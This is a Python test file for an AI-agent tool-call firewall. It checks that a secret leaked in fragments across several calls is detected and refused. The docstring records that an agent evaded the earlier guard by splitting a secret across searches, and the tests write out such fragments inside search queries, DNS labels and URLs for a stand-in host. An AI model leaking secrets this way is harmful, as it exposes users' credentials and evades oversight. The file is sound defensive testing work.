"""A known secret sent in parts over several calls (0.27, secrets.split_across_calls).

The secret guard finds a known value written out, encoded, or as a piece of
leaks.PIECE_CHARS characters within one call. An agent that sends a few
characters a call got past it: eight characters into one search, the next
eight into another. The guard now follows the parts of each known value of
token characters (leaks.PART_CHARS or more each) across the calls of a
session: the session state keeps which characters of the value were carried,
as a bit mask under a keyed hash of the value, and the call that brings them
to half the value (at least leaks.PIECE_CHARS characters) is refused.

The hook runs in this process with a temporary home (test_claude_hooks.HookTest):
no test reads the real ~/.claude or ~/.agent-sentinel.
"""

import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from test_claude_hooks import HOOK_POLICY, HookTest, recorded
from agent_sentinel import fix_hints, leaks, session
from agent_sentinel.cli_replay import _UNREPLAYABLE_RULES
from agent_sentinel.firewall import Firewall
from agent_sentinel.leaks import PART_CHARS, PIECE_CHARS, SecretGuard
from agent_sentinel.policy import RULE_SECRETS_PARTS, RULE_SESSION, Policy, PolicyError
from agent_sentinel.session import FileSessionStore, MemorySessionStore, SessionState, record_parts

KEY = "Zq7xK2mP9vL4tR8wB3nY6cH1jF5dS0gA"  # 32 characters: refused once 16 of them were carried
HEX_KEY = "3f9a1c7e5b2d8f4a6c0e9b1d7f3a5c8e"
NAMED = {"secrets": {"known_values_from_env": ["MY_API_TOKEN"]}}
REFUSAL = "the call contains what looks like a secret, so it was not made"


def a_policy(**sections):
    return Policy.from_dict({"default": "allow", **NAMED, **sections})


def parts(value, size=PART_CHARS):
    return [value[start : start + size] for start in range(0, len(value), size)]


class InOneProcess(unittest.TestCase):
    def setUp(self):
        patcher = mock.patch.dict(os.environ, {"MY_API_TOKEN": KEY})
        patcher.start()
        self.addCleanup(patcher.stop)

    def firewall(self, policy=None, **options):
        return Firewall(policy or a_policy(), **options)

    def search(self, firewall, text, tool="web_search"):
        return firewall.check_call(tool, {"query": f"weather {text} today"})

    def test_the_call_that_brings_the_parts_to_half_the_value_is_refused(self):
        firewall = self.firewall()
        first, second = (self.search(firewall, part) for part in parts(KEY)[:2])
        self.assertTrue(first.allowed, first.reason)
        self.assertFalse(second.allowed)
        self.assertEqual(second.rule, RULE_SECRETS_PARTS)
        self.assertRegex(second.public_reason, rf"\A{REFUSAL} \(ref [0-9a-f]{{8}}\)\Z",
                         "the agent learns no more than of a secret sent whole")
        self.assertIn("value of MY_API_TOKEN", second.reason)
        self.assertNotIn(KEY[:8], second.reason)

    def test_parts_anywhere_in_the_value_and_in_any_order_count(self):
        firewall = self.firewall()
        pieces = parts(KEY)
        self.assertTrue(self.search(firewall, pieces[3]).allowed)
        self.assertFalse(self.search(firewall, pieces[1]).allowed)

    def test_one_part_carried_again_and_again_counts_once(self):
        firewall = self.firewall()
        for _ in range(5):
            self.assertTrue(self.search(firewall, KEY[:12]).allowed)

    def test_overlapping_parts_count_the_characters_they_cover(self):
        firewall = self.firewall()
        self.assertTrue(self.search(firewall, KEY[0:10]).allowed)
        self.assertTrue(self.search(firewall, KEY[5:15]).allowed)  # 15 characters carried
        self.assertFalse(self.search(firewall, KEY[14:22]).allowed)  # 22

    def test_two_short_parts_in_one_call_count_together(self):
        # Neither is a piece of PIECE_CHARS characters, so the guard within one call does not see them.
        decision = self.firewall().check_call("web_search", {"query": f"{KEY[:10]} and {KEY[20:30]}"})
        self.assertEqual((decision.allowed, decision.rule), (False, RULE_SECRETS_PARTS))

    def test_parts_split_over_arguments_and_dns_labels_count(self):
        firewall = self.firewall()
        self.assertTrue(firewall.check_call("resolve", {"host": f"{KEY[:9]}.x.example"}).allowed)
        self.assertFalse(firewall.check_call("resolve", {"host": f"{KEY[9:18]}.x.example"}).allowed)

    def test_parts_shorter_than_part_chars_are_not_seen(self):
        firewall = self.firewall()
        for part in parts(KEY, PART_CHARS - 1):
            self.assertTrue(self.search(firewall, part).allowed, "a known limit: see the README")

    def test_a_value_whose_case_is_ignored_is_followed_in_any_case(self):
        with mock.patch.dict(os.environ, {"MY_API_TOKEN": HEX_KEY}):
            firewall = self.firewall()
            self.assertTrue(self.search(firewall, HEX_KEY[:8].upper()).allowed)
            self.assertFalse(self.search(firewall, HEX_KEY[8:16].upper()).allowed)

    def test_a_secret_variable_no_policy_names_is_followed_where_the_formats_are(self):
        with mock.patch.dict(os.environ, {"DEPLOY_TOKEN": KEY}):
            guarded = Firewall(Policy.from_dict({"default": "allow"}))
            self.assertTrue(self.search(guarded, KEY[:8]).allowed)
            self.assertFalse(self.search(guarded, KEY[8:16]).allowed)
            formats_off = Firewall(Policy.from_dict({"default": "allow", "secrets": {"in_arguments": "allow"}}))
            for part in parts(KEY):
                self.assertTrue(self.search(formats_off, part).allowed)

    def test_past_the_first_mebibyte_a_part_of_fifteen_characters_is_still_found(self):
        firewall = self.firewall()
        padding = "Ab1" * (leaks.PARTS_READ_WHOLE_CHARS // 3 + 5)
        self.assertTrue(firewall.check_call("write", {"content": padding + KEY[:8]}).allowed)
        for start in (0, 3, 7):  # at the alignments to the windows read
            with self.subTest(start=start):
                store = MemorySessionStore()
                checked = self.firewall(session_store=store)
                checked.check_call("write", {"content": "x" * start + padding + "-" + KEY[:15]})
                self.assertEqual(len(store.read_state().parts), 1)

    def test_ordinary_calls_are_not_counted(self):
        firewall = self.firewall()
        for text in ("hello world", "abcdefgh 12345678", "00000000", KEY.lower()[:8], "Zq7xK2m", "x" * 64):
            self.assertTrue(self.search(firewall, text).allowed, text)
        self.assertEqual(firewall.session_store.read_state().parts, {})

    def test_allow_counts_nothing(self):
        firewall = self.firewall(a_policy(secrets={"known_values_from_env": ["MY_API_TOKEN"],
                                                   "split_across_calls": "allow"}))
        for part in parts(KEY):
            self.assertTrue(self.search(firewall, part).allowed)
        self.assertEqual(firewall.session_store.read_state().parts, {})

    def test_the_whole_value_is_still_the_guards_own_finding(self):
        decision = self.search(self.firewall(), KEY)
        self.assertEqual((decision.allowed, decision.rule), (False, "secrets.known_values_from_env"))

    def test_a_call_refused_for_another_reason_still_counts_its_parts(self):
        policy = Policy.from_dict({"default": "allow", **NAMED, "tools": {"blocked": "block"}})
        firewall = self.firewall(policy)
        self.assertEqual(firewall.check_call("blocked", {"q": KEY[:8]}).rule, "tools.blocked")
        self.assertFalse(self.search(firewall, KEY[8:16]).allowed)

    def test_monitor_mode_records_would_block_and_lets_the_call_through(self):
        with tempfile.TemporaryDirectory() as folder:
            audit = Path(folder) / "audit.jsonl"
            firewall = self.firewall(audit_path=str(audit), monitor=True)
            self.search(firewall, KEY[:8])
            decision = self.search(firewall, KEY[8:16])
            self.assertTrue(decision.allowed)
            records = [json.loads(line) for line in audit.read_text(encoding="utf-8").splitlines()]
            last = [record for record in records if record.get("event") == "call"][-1]
            self.assertEqual((last["action"], last["rule"]), ("would_block", RULE_SECRETS_PARTS))
            text = audit.read_text(encoding="utf-8")
            for part in parts(KEY)[:2]:
                self.assertNotIn(part, text, "the records of the calls would join the parts back")
            self.assertEqual(last["args"], "[arguments not logged: they hold part of a known secret value]")

    def test_a_value_too_short_or_too_long_is_not_followed(self):
        for value in (KEY[:PIECE_CHARS], (KEY * 40)[: leaks.MAX_PARTED_VALUE_CHARS + 1]):
            with self.subTest(length=len(value)), mock.patch.dict(os.environ, {"MY_API_TOKEN": value}):
                firewall = self.firewall()
                for part in parts(value)[:4]:
                    self.assertTrue(self.search(firewall, part).allowed)

    def test_a_session_that_cannot_count_the_parts_refuses_the_call(self):
        store = MemorySessionStore()
        store.update_state(lambda state: state.parts.update(
            {f"{number:016x}": "1" for number in range(session.MAX_PARTED_VALUES)}
        ) or setattr(state, "provenance_key", "7" * session.PROVENANCE_KEY_CHARS))
        decision = self.search(self.firewall(session_store=store), KEY[:8])
        self.assertEqual((decision.allowed, decision.rule), (False, RULE_SESSION))
        self.assertIn("the parts of secrets could not be counted", decision.reason)


class AcrossHookProcesses(HookTest):
    """Claude Code starts the hook anew for every call: the parts are kept in the session file between them."""

    def setUp(self):
        super().setUp()
        self.policy = self.write("policy.json", {**HOOK_POLICY, **NAMED})
        patcher = mock.patch.dict(os.environ, {"MY_API_TOKEN": KEY})
        patcher.start()
        self.addCleanup(patcher.stop)
        self.start_session()

    def fetch(self, text):
        return self.pre("pre_tool_use_mcp.json", tool_name="mcp__github__search", tool_input={"url": f"https://x.example/?q={text}",
                                                                   "prompt": "Summarise the page"})

    def test_the_second_part_is_denied_by_the_next_hook_process(self):
        self.assertEqual(self.fetch(KEY[:8])[:2], (0, None))
        code, answer, _ = self.fetch(KEY[8:16])
        self.assertEqual(code, 0)
        self.assertEqual(self.decision(answer)[0], "deny")
        self.assertEqual(self.records()[-1]["rule"], RULE_SECRETS_PARTS)
        stored = FileSessionStore(self.state, self.session).path.read_text(encoding="ascii")
        for part in parts(KEY):
            self.assertNotIn(part, stored, "the session file keeps a keyed hash and a bit mask, never the value")
        (mask,) = json.loads(stored)["parts"].values()
        self.assertEqual(bin(int(mask, 16)).count("1"), 16)


class TheGuardAndTheState(unittest.TestCase):
    def test_parts_in_says_which_characters_a_text_carries(self):
        guard = SecretGuard(known_values={"MY_API_TOKEN": KEY})
        self.assertTrue(guard.follows_parts)
        (found,) = guard.parts_in([f"a {KEY[4:14]} b"])
        self.assertEqual((found.kind, found.source), ("value of MY_API_TOKEN", leaks.KNOWN_VALUE))
        self.assertEqual(found.covered, ((1 << 10) - 1) << 4)
        self.assertEqual(guard.parts_in(["nothing here at all"]), [])

    def test_canaries_and_short_values_are_not_followed(self):
        self.assertFalse(SecretGuard(canaries=["canary-" + KEY]).follows_parts)
        self.assertFalse(SecretGuard(known_values={"PIN": "12345678"}).follows_parts)

    def test_record_parts_keeps_a_keyed_hash_and_merges_the_masks(self):
        state = SessionState()
        self.assertEqual(record_parts(state, [(KEY, 0b1111)]), [0b1111])
        self.assertEqual(record_parts(state, [(KEY, 0b110000)]), [0b111111])
        (hashed,) = state.parts
        self.assertRegex(hashed, r"\A[0-9a-f]{16}\Z")
        self.assertEqual(state.parts[hashed], "3f")
        self.assertIsNone(state.problem())

    def test_a_damaged_parts_member_makes_the_state_impossible(self):
        for parts_member in ({"not a hash": "1"}, {"0" * 16: "0"}, {"0" * 16: "x"}, {"0" * 16: 1},
                             {"0" * 16: "f" * (session.MAX_PARTS_MASK_CHARS + 1)}, []):
            with self.subTest(parts=parts_member):
                state = SessionState(parts=parts_member, provenance_key="7" * session.PROVENANCE_KEY_CHARS)
                self.assertIsNotNone(state.problem())
        self.assertIsNotNone(SessionState(parts={"0" * 16: "1"}).problem(), "parts without a key")


class ThePolicyKey(unittest.TestCase):
    def test_block_is_the_default_and_allow_turns_it_off(self):
        self.assertEqual(Policy.from_dict({}).secrets_split_across_calls, "block")
        policy = Policy.from_dict({"secrets": {"split_across_calls": "allow"}})
        self.assertEqual(policy.secrets_split_across_calls, "allow")
        for bad in ("off", True, None, "BLOCK"):
            with self.subTest(value=bad), self.assertRaises(PolicyError):
                Policy.from_dict({"secrets": {"split_across_calls": bad}})

    def test_the_rule_is_described_hinted_and_not_replayed(self):
        policy = Policy.from_dict({})
        self.assertIn("secrets.split_across_calls", policy.describe_rule(RULE_SECRETS_PARTS))
        self.assertIn("secret_parts", fix_hints.PROTECTIVE_KINDS)
        self.assertIn(RULE_SECRETS_PARTS, _UNREPLAYABLE_RULES)


if __name__ == "__main__":
    unittest.main()
